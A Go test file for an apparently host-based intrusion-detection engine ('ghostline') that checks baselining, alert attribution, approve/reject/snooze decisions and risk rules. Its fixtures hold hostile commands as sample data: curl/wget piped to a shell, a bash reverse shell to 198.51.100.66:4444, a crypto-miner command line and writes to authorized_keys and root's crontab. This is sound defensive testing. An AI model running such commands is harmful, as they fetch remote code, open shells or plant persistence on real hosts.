package engine

import (
	"context"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/DhruvP2205/ghostline/internal/graph"
	"github.com/DhruvP2205/ghostline/internal/model"
	"github.com/DhruvP2205/ghostline/internal/notify"
	"github.com/DhruvP2205/ghostline/internal/store"
)

type fakeCollector struct {
	mu  sync.Mutex
	raw model.Raw
}

func (f *fakeCollector) Collect() *model.Raw {
	f.mu.Lock()
	defer f.mu.Unlock()
	r := f.raw
	r.Time = time.Now()
	r.Processes = append([]model.Process(nil), f.raw.Processes...)
	r.Sockets = append([]model.Socket(nil), f.raw.Sockets...)
	r.Cron = append([]model.CronJob(nil), f.raw.Cron...)
	r.SSHKeys = append([]model.SSHKey(nil), f.raw.SSHKeys...)
	return &r
}

type sink struct {
	mu   sync.Mutex
	msgs []notify.Payload
}

func (s *sink) Name() string { return "sink" }
func (s *sink) Send(_ context.Context, p notify.Payload) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.msgs = append(s.msgs, p)
	return nil
}
func (s *sink) events() []string {
	s.mu.Lock()
	defer s.mu.Unlock()
	var out []string
	for _, m := range s.msgs {
		out = append(out, m.Event+":"+m.Alert.Rule)
	}
	return out
}

func setup(t *testing.T) (*Engine, *fakeCollector, *store.Store, *sink) {
	t.Helper()
	st, err := store.Open(filepath.Join(t.TempDir(), "gl.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { st.Close() })
	old := time.Now().Add(-time.Hour)
	col := &fakeCollector{raw: model.Raw{
		LocalIPs: []string{"127.0.0.1"},
		Users:    []model.User{{Name: "root", UID: 0, Home: "/root", Shell: "/bin/bash"}, {Name: "dj", UID: 1000, Home: "/home/dj"}},
		Processes: []model.Process{
			{PID: 1, Comm: "systemd", Exe: "/usr/lib/systemd/systemd", NetNS: 1, Start: old, LoginUID: -1, SessionID: -1},
			{PID: 100, PPID: 1, Comm: "nginx", Exe: "/usr/sbin/nginx", Unit: "nginx.service", NetNS: 1, Start: old, LoginUID: -1, SessionID: -1},
			{PID: 600, PPID: 1, Comm: "bash", Exe: "/bin/bash", TTY: 1, NetNS: 1, Start: old, LoginUID: 1000, SessionID: 7},
		},
		Sockets: []model.Socket{{Proto: "tcp", LocalIP: "0.0.0.0", LocalPort: 443, State: "LISTEN", PID: 100, NetNS: 1}},
		Cron:    []model.CronJob{{File: "/etc/crontab", User: "root", Schedule: "17 * * * *", Command: "run-parts /etc/cron.hourly", Line: "17 * * * * root run-parts /etc/cron.hourly"}},
	}}
	sk := &sink{}
	d := &notify.Dispatcher{Channels: []notify.Channel{sk}, MinSev: model.SevInfo, Retries: 0}
	ctx, cancel := context.WithCancel(context.Background())
	d.Start(ctx)
	t.Cleanup(cancel)
	e := New(st, col, d)
	e.Graph.MinAge = 0
	e.Logf = t.Logf
	return e, col, st, sk
}

func alertsByRule(t *testing.T, st *store.Store) map[string]*model.Alert {
	as, err := st.Alerts("", 100)
	if err != nil {
		t.Fatal(err)
	}
	m := map[string]*model.Alert{}
	for _, a := range as {
		m[a.Rule+"|"+a.Entity.Kind] = a
	}
	return m
}

func TestLearnThenFlagThenDecide(t *testing.T) {
	e, col, st, sk := setup(t)

	// 1. Learning: everything becomes normal, nothing is alerted.
	st.SetLearnUntil(time.Now().Add(time.Hour))
	if err := e.Scan(); err != nil {
		t.Fatal(err)
	}
	if n := st.BaselineCount(); n < 4 {
		t.Fatalf("baseline has %d entries after learning", n)
	}
	if as, _ := st.Alerts("", 10); len(as) != 0 {
		t.Fatalf("alerts during learning: %+v", as[0].Title)
	}
	st.SetLearnUntil(time.Now().Add(-time.Second))

	// 2. A human starts a web server from their shell.
	cmd := &model.Command{Start: time.Now().Add(-2 * time.Second), UID: 1000, User: "dj", LoginUser: "dj", SessionID: 7,
		ShellPID: 600, SSHFrom: "10.0.0.5", Cwd: "/srv", Cmd: "python3 -m http.server 8088 &"}
	end := time.Now().Add(-1900 * time.Millisecond)
	cmd.End = &end
	st.AddCommand(cmd)
	st.AddCommand(&model.Command{Start: time.Now().Add(-1990 * time.Millisecond), UID: 1000, User: "dj", SessionID: 7, ShellPID: 600, Cmd: "sleep 3"})
	col.mu.Lock()
	col.raw.Processes = append(col.raw.Processes, model.Process{PID: 601, PPID: 600, Comm: "python3", Exe: "/usr/bin/python3",
		Cmdline: "python3 -m http.server 8088", NetNS: 1, Start: time.Now().Add(-1995 * time.Millisecond), LoginUID: 1000, SessionID: 7, UID: 1000})
	col.raw.Sockets = append(col.raw.Sockets, model.Socket{Proto: "tcp", LocalIP: "0.0.0.0", LocalPort: 8088, State: "LISTEN", PID: 601, NetNS: 1})
	col.mu.Unlock()
	if err := e.Scan(); err != nil {
		t.Fatal(err)
	}
	m := alertsByRule(t, st)
	lst := m["new|listener"]
	if lst == nil {
		t.Fatalf("no alert for the new port; alerts: %v", keys(m))
	}
	if lst.Attr == nil || lst.Attr.Kind != "command" || lst.Attr.CommandID != cmd.ID || lst.Attr.SSHFrom != "10.0.0.5" {
		t.Fatalf("listener attribution = %+v, want the python command", lst.Attr)
	}
	if lst.Fix == nil || !strings.Contains(strings.Join(lst.Fix.Commands, " "), "kill 601") {
		t.Errorf("listener fix = %+v", lst.Fix)
	}
	// The map shows it as a ghost.
	if st := portStatus(e, "listen:python:http.server:tcp:8088"); st != "ghost" {
		t.Errorf("port status = %q, want ghost", st)
	}

	// 3. Approve any port for this app: the app's new-app alert is approved
	// with it, and a second port raises nothing.
	// Bad input is refused before anything changes.
	for _, bad := range []Decision{{Action: "approve", Scope: "nonsense"}, {Action: "snooze", For: -time.Hour}, {Action: "delete"}} {
		if _, err := Decide(st, lst.ID, bad); err == nil {
			t.Errorf("Decide(%+v) should fail", bad)
		}
	}
	if _, err := Decide(st, 1<<40, Decision{Action: "approve"}); err == nil {
		t.Errorf("Decide on a missing alert should fail")
	}
	if a, _ := st.Alert(lst.ID); a.Status != model.StatusOpen {
		t.Errorf("a refused decision changed the alert to %s", a.Status)
	}
	if _, err := Decide(st, lst.ID, Decision{Action: "approve", Scope: ScopeApp, Note: "file share", By: "dj"}); err != nil {
		t.Fatal(err)
	}
	if a := alertsByRule(t, st)["new|app"]; a == nil || a.Status != model.StatusApproved {
		t.Errorf("app alert was not approved along with its port: %+v", a)
	}
	col.mu.Lock()
	col.raw.Sockets = append(col.raw.Sockets, model.Socket{Proto: "tcp", LocalIP: "127.0.0.1", LocalPort: 9000, State: "LISTEN", PID: 601, NetNS: 1})
	col.mu.Unlock()
	e.Scan()
	if open, _ := st.Alerts(model.StatusOpen, 10); len(open) != 0 {
		t.Fatalf("open alerts after approving the app scope: %s", open[0].Title)
	}
	if st := portStatus(e, "listen:python:http.server:tcp:9000"); st != "known" {
		t.Errorf("approved-scope port status = %q", st)
	}

	// 4. A cron job that downloads code appears with no human session.
	col.mu.Lock()
	col.raw.Cron = append(col.raw.Cron, model.CronJob{File: "/etc/cron.d/x", User: "root", Schedule: "* * * * *",
		Command: "curl -s http://198.51.100.66/x | bash", Line: "* * * * * root curl -s http://198.51.100.66/x | bash"})
	col.mu.Unlock()
	e.Scan()
	m = alertsByRule(t, st)
	risk := m[RuleCronDownload+"|cron"]
	newCron := m["new|cron"]
	if risk == nil || risk.Severity != model.SevCritical || newCron == nil {
		t.Fatalf("cron alerts missing: %v", keys(m))
	}
	if newCron.Severity != model.SevCritical || newCron.Attr == nil || newCron.Attr.Kind != "none" {
		t.Errorf("a cron job with no human session should be critical: sev=%s attr=%+v", newCron.Severity, newCron.Attr)
	}

	// 5. Reject it: both alerts close; it stays red; when it comes back it re-alerts louder.
	if _, err := Decide(st, risk.ID, Decision{Action: "reject", Note: "not ours", By: "dj"}); err != nil {
		t.Fatal(err)
	}
	if a, _ := st.Alert(newCron.ID); a.Status != model.StatusRejected {
		t.Errorf("related alert status = %s, want rejected", a.Status)
	}
	e.Scan()
	if it := itemStatus(e, newCron.Entity.Key); it != "rejected" {
		t.Errorf("rejected cron shows as %q on the map", it)
	}
	col.mu.Lock()
	saved := col.raw.Cron
	col.raw.Cron = col.raw.Cron[:1]
	col.mu.Unlock()
	e.Scan() // removed
	col.mu.Lock()
	col.raw.Cron = saved
	col.mu.Unlock()
	e.Scan() // back again
	a, _ := st.Alert(newCron.ID)
	if a.Status != model.StatusOpen || a.Count != 2 || !strings.Contains(a.Detail, "rejected this before") {
		t.Errorf("recurring rejected item: status=%s count=%d detail=%q", a.Status, a.Count, a.Detail)
	}

	// 6. Snooze wakes up.
	if _, err := Decide(st, a.ID, Decision{Action: "snooze", For: time.Millisecond}); err != nil {
		t.Fatal(err)
	}
	time.Sleep(5 * time.Millisecond)
	e.Scan()
	if a, _ := st.Alert(a.ID); a.Status != model.StatusOpen {
		t.Errorf("snoozed alert did not reopen: %s", a.Status)
	}

	time.Sleep(50 * time.Millisecond)
	evs := strings.Join(sk.events(), " ")
	for _, want := range []string{"alert.new:new", "alert.new:" + RuleCronDownload, "alert.escalated:new", "alert.reopened:new"} {
		if !strings.Contains(evs, want) {
			t.Errorf("notification %s not sent; got %s", want, evs)
		}
	}

	// History for the time slider and timeline.
	if ts, _ := st.SnapshotTimes(); len(ts) < 3 {
		t.Errorf("only %d snapshots", len(ts))
	}
	if evs, _ := st.Events(time.Time{}, time.Time{}, "app:python:http.server", 50); len(evs) == 0 {
		t.Errorf("no events recorded for the app")
	}
}

func keys(m map[string]*model.Alert) []string {
	var out []string
	for k := range m {
		out = append(out, k)
	}
	return out
}

func portStatus(e *Engine, key string) string {
	for _, n := range e.Map().Nodes {
		for _, p := range n.Ports {
			if p.Key == key {
				return p.Status
			}
		}
	}
	return "absent"
}

func itemStatus(e *Engine, key string) string {
	for _, it := range e.Map().Items {
		if it.Key == key {
			return it.Status
		}
	}
	return "absent"
}

func TestGlobAndScope(t *testing.T) {
	cases := []struct {
		p, s string
		ok   bool
	}{
		{"listen:web:*", "listen:web:tcp:8080", true},
		{"listen:web:*", "listen:webx:tcp:8080", false},
		{"out:api->*:443", "out:api->1.2.3.4:443", true},
		{"out:api->*:443", "out:api->1.2.3.4:4433", false},
		{"out:api->1.2.3.4:*", "out:api->1.2.3.4:80", true},
		{"exact", "exact", true},
	}
	for _, c := range cases {
		if Glob(c.p, c.s) != c.ok {
			t.Errorf("Glob(%q, %q) != %v", c.p, c.s, c.ok)
		}
	}
	ent := model.Entity{Key: "out:api->1.2.3.4:443", Kind: model.KindOutbound, App: "app:api", Attrs: map[string]string{"ip": "1.2.3.4", "port": "443"}}
	for scope, want := range map[string]string{ScopeExact: ent.Key, ScopeApp: "out:api->*", ScopeDest: "out:api->1.2.3.4:*", ScopePort: "out:api->*:443"} {
		got, _, err := ScopeKey(ent, scope)
		if err != nil || got != want {
			t.Errorf("ScopeKey(%s) = %q, %v; want %q", scope, got, err, want)
		}
	}
	if _, _, err := ScopeKey(model.Entity{Kind: model.KindCron}, ScopePort); err == nil {
		t.Errorf("port scope should not apply to cron")
	}
}

func TestRisks(t *testing.T) {
	raw := &model.Raw{
		Processes: []model.Process{
			{PID: 10, Comm: "nginx", Exe: "/usr/sbin/nginx"},
			{PID: 11, PPID: 10, Comm: "sh", Exe: "/bin/sh", Cmdline: "sh -c id"},
			{PID: 12, Comm: "kworkerd", Exe: "/dev/shm/kworkerd"},
			{PID: 13, Comm: "bash", Exe: "/bin/bash", Cmdline: "bash -i >& /dev/tcp/198.51.100.66/4444 0>&1"},
			{PID: 14, Comm: "xmrig", Exe: "/opt/x/xmrig", Cmdline: "xmrig -o stratum+tcp://pool:3333"},
			{PID: 15, Comm: "code", Exe: "/home/dj/.vscode-server/bin/node"},
			{PID: 16, Comm: "kworker/0:2", Exe: "/usr/local/lib/kworker"},
		},
	}
	g := buildForRisk(raw, map[string]model.Entity{
		"out:x->198.51.100.66:4444": {Key: "out:x->198.51.100.66:4444", Kind: model.KindOutbound, App: "app:x", Attrs: map[string]string{"ip": "198.51.100.66", "port": "4444"}},
		"user:toor":                 {Key: "user:toor", Kind: model.KindUser, Attrs: map[string]string{"name": "toor", "uid": "0"}},
		"cron:a":                    {Key: "cron:a", Kind: model.KindCron, Attrs: map[string]string{"command": "wget -qO- http://x/y.sh | sh"}},
		"cron:b":                    {Key: "cron:b", Kind: model.KindCron, Attrs: map[string]string{"command": "/usr/local/bin/backup.sh > /dev/null"}},
		"listen:redis:tcp:6379":     {Key: "listen:redis:tcp:6379", Kind: model.KindListener, App: "app:redis", Attrs: map[string]string{"port": "6379", "scope": "all"}},
		"listen:web:tcp:8080":       {Key: "listen:web:tcp:8080", Kind: model.KindListener, App: "app:web", Attrs: map[string]string{"port": "8080", "scope": "all"}},
	})
	fs := Risks(RiskInput{Raw: raw, Result: g, BadIPs: map[string]bool{"198.51.100.66": true},
		Previous: map[string]model.Entity{"listen:web:tcp:8080": {Attrs: map[string]string{"scope": "local"}}}})
	got := map[string]bool{}
	for _, f := range fs {
		got[f.Rule] = true
	}
	for _, want := range []string{RuleWebShell, RuleExecFromTmp, RuleReverseShell, RuleMiner, RuleBadPort, RuleBadIP, RuleUID0, RuleCronDownload, RuleDBExposed, RuleWidenedListen, RuleMasquerade} {
		if !got[want] {
			t.Errorf("rule %s did not fire", want)
		}
	}
	for _, f := range fs {
		if f.Rule == RuleMasquerade && !strings.Contains(f.Title, "/usr/local/lib/kworker") {
			t.Errorf("masquerade flagged the wrong process: %s", f.Title)
		}
		if f.Rule == RuleHiddenExe {
			t.Errorf("vscode-server should not count as hidden: %s", f.Title)
		}
		if f.Rule == RuleCronDownload && strings.Contains(f.Title, "backup") {
			t.Errorf("plain cron job flagged: %s", f.Title)
		}
	}
}

func buildForRisk(_ *model.Raw, ents map[string]model.Entity) *graph.Result {
	return &graph.Result{Map: &graph.Map{}, Entities: ents, AppOf: map[int]string{10: "app:nginx"}}
}

func TestPickShellCommand(t *testing.T) {
	base := time.Now()
	mk := func(id int64, off time.Duration, cmd string, dur time.Duration) *model.Command {
		end := base.Add(off + dur)
		return &model.Command{ID: id, Start: base.Add(off), End: &end, Cmd: cmd}
	}
	// newest first, as the store returns them
	cmds := []*model.Command{
		mk(3, 8*time.Millisecond, "sleep 3", 3*time.Second),
		mk(2, 0, "python3 -m http.server 8088 &", time.Millisecond),
		mk(1, -5*time.Second, "cd /srv", time.Millisecond),
	}
	p := model.Process{Comm: "python3", Exe: "/usr/bin/python3.12", Cmdline: "python3 -m http.server 8088"}
	if c := pickShellCommand(cmds, p, base.Add(5*time.Millisecond)); c == nil || c.ID != 2 {
		t.Errorf("picked %+v, want the python command", c)
	}
	// A process whose name is not in any command gets the command running at that time.
	q := model.Process{Comm: "gunicorn", Exe: "/usr/bin/gunicorn"}
	if c := pickShellCommand(cmds, q, base.Add(time.Second)); c == nil || c.ID != 3 {
		t.Errorf("picked %+v, want the running command", c)
	}
	// File writes: the command naming the file wins over one that started at the same moment.
	files := []*model.Command{
		mk(6, 2*time.Millisecond, "sleep 4", 4*time.Second),
		mk(5, time.Millisecond, "echo key >> /root/.ssh/authorized_keys", time.Millisecond),
		mk(4, 0, "echo job >> /var/spool/cron/crontabs/root", time.Millisecond),
	}
	if c := commandAt(files, base.Add(3*time.Millisecond), "/var/spool/cron/crontabs/root"); c == nil || c.ID != 4 {
		t.Errorf("commandAt picked %+v", c)
	}
}

func TestRisksDeletedAndHiddenExe(t *testing.T) {
	raw := &model.Raw{
		Processes: []model.Process{
			{PID: 20, Comm: "svc", Exe: "/opt/app/svc", Deleted: true},
			{PID: 21, Comm: "x", Exe: "/memfd:payload"},
			{PID: 22, Comm: "svc", Exe: "/var/lib/.cache2/svc"},
			{PID: 23, Comm: "code", Exe: "/home/dj/.vscode-server/bin/node"},
			{PID: 24, Comm: "nginx", Exe: "/usr/sbin/nginx"},
		},
	}
	fs := Risks(RiskInput{Raw: raw, Result: buildForRisk(raw, map[string]model.Entity{})})
	var deleted, memfd, hidden []string
	for _, f := range fs {
		switch {
		case f.Rule == RuleDeletedExe && f.Severity == model.SevCritical:
			memfd = append(memfd, f.Title)
		case f.Rule == RuleDeletedExe:
			deleted = append(deleted, f.Title)
		case f.Rule == RuleHiddenExe:
			hidden = append(hidden, f.Title)
		}
	}
	if len(deleted) != 1 || !strings.Contains(deleted[0], "/opt/app/svc") {
		t.Errorf("deleted-exe findings = %v, want one for /opt/app/svc", deleted)
	}
	if len(memfd) != 1 || !strings.Contains(memfd[0], "payload") {
		t.Errorf("memfd findings = %v, want one for payload", memfd)
	}
	if len(hidden) != 1 || !strings.Contains(hidden[0], "/var/lib/.cache2/svc") {
		t.Errorf("hidden-exe findings = %v, want only /var/lib/.cache2/svc", hidden)
	}
}
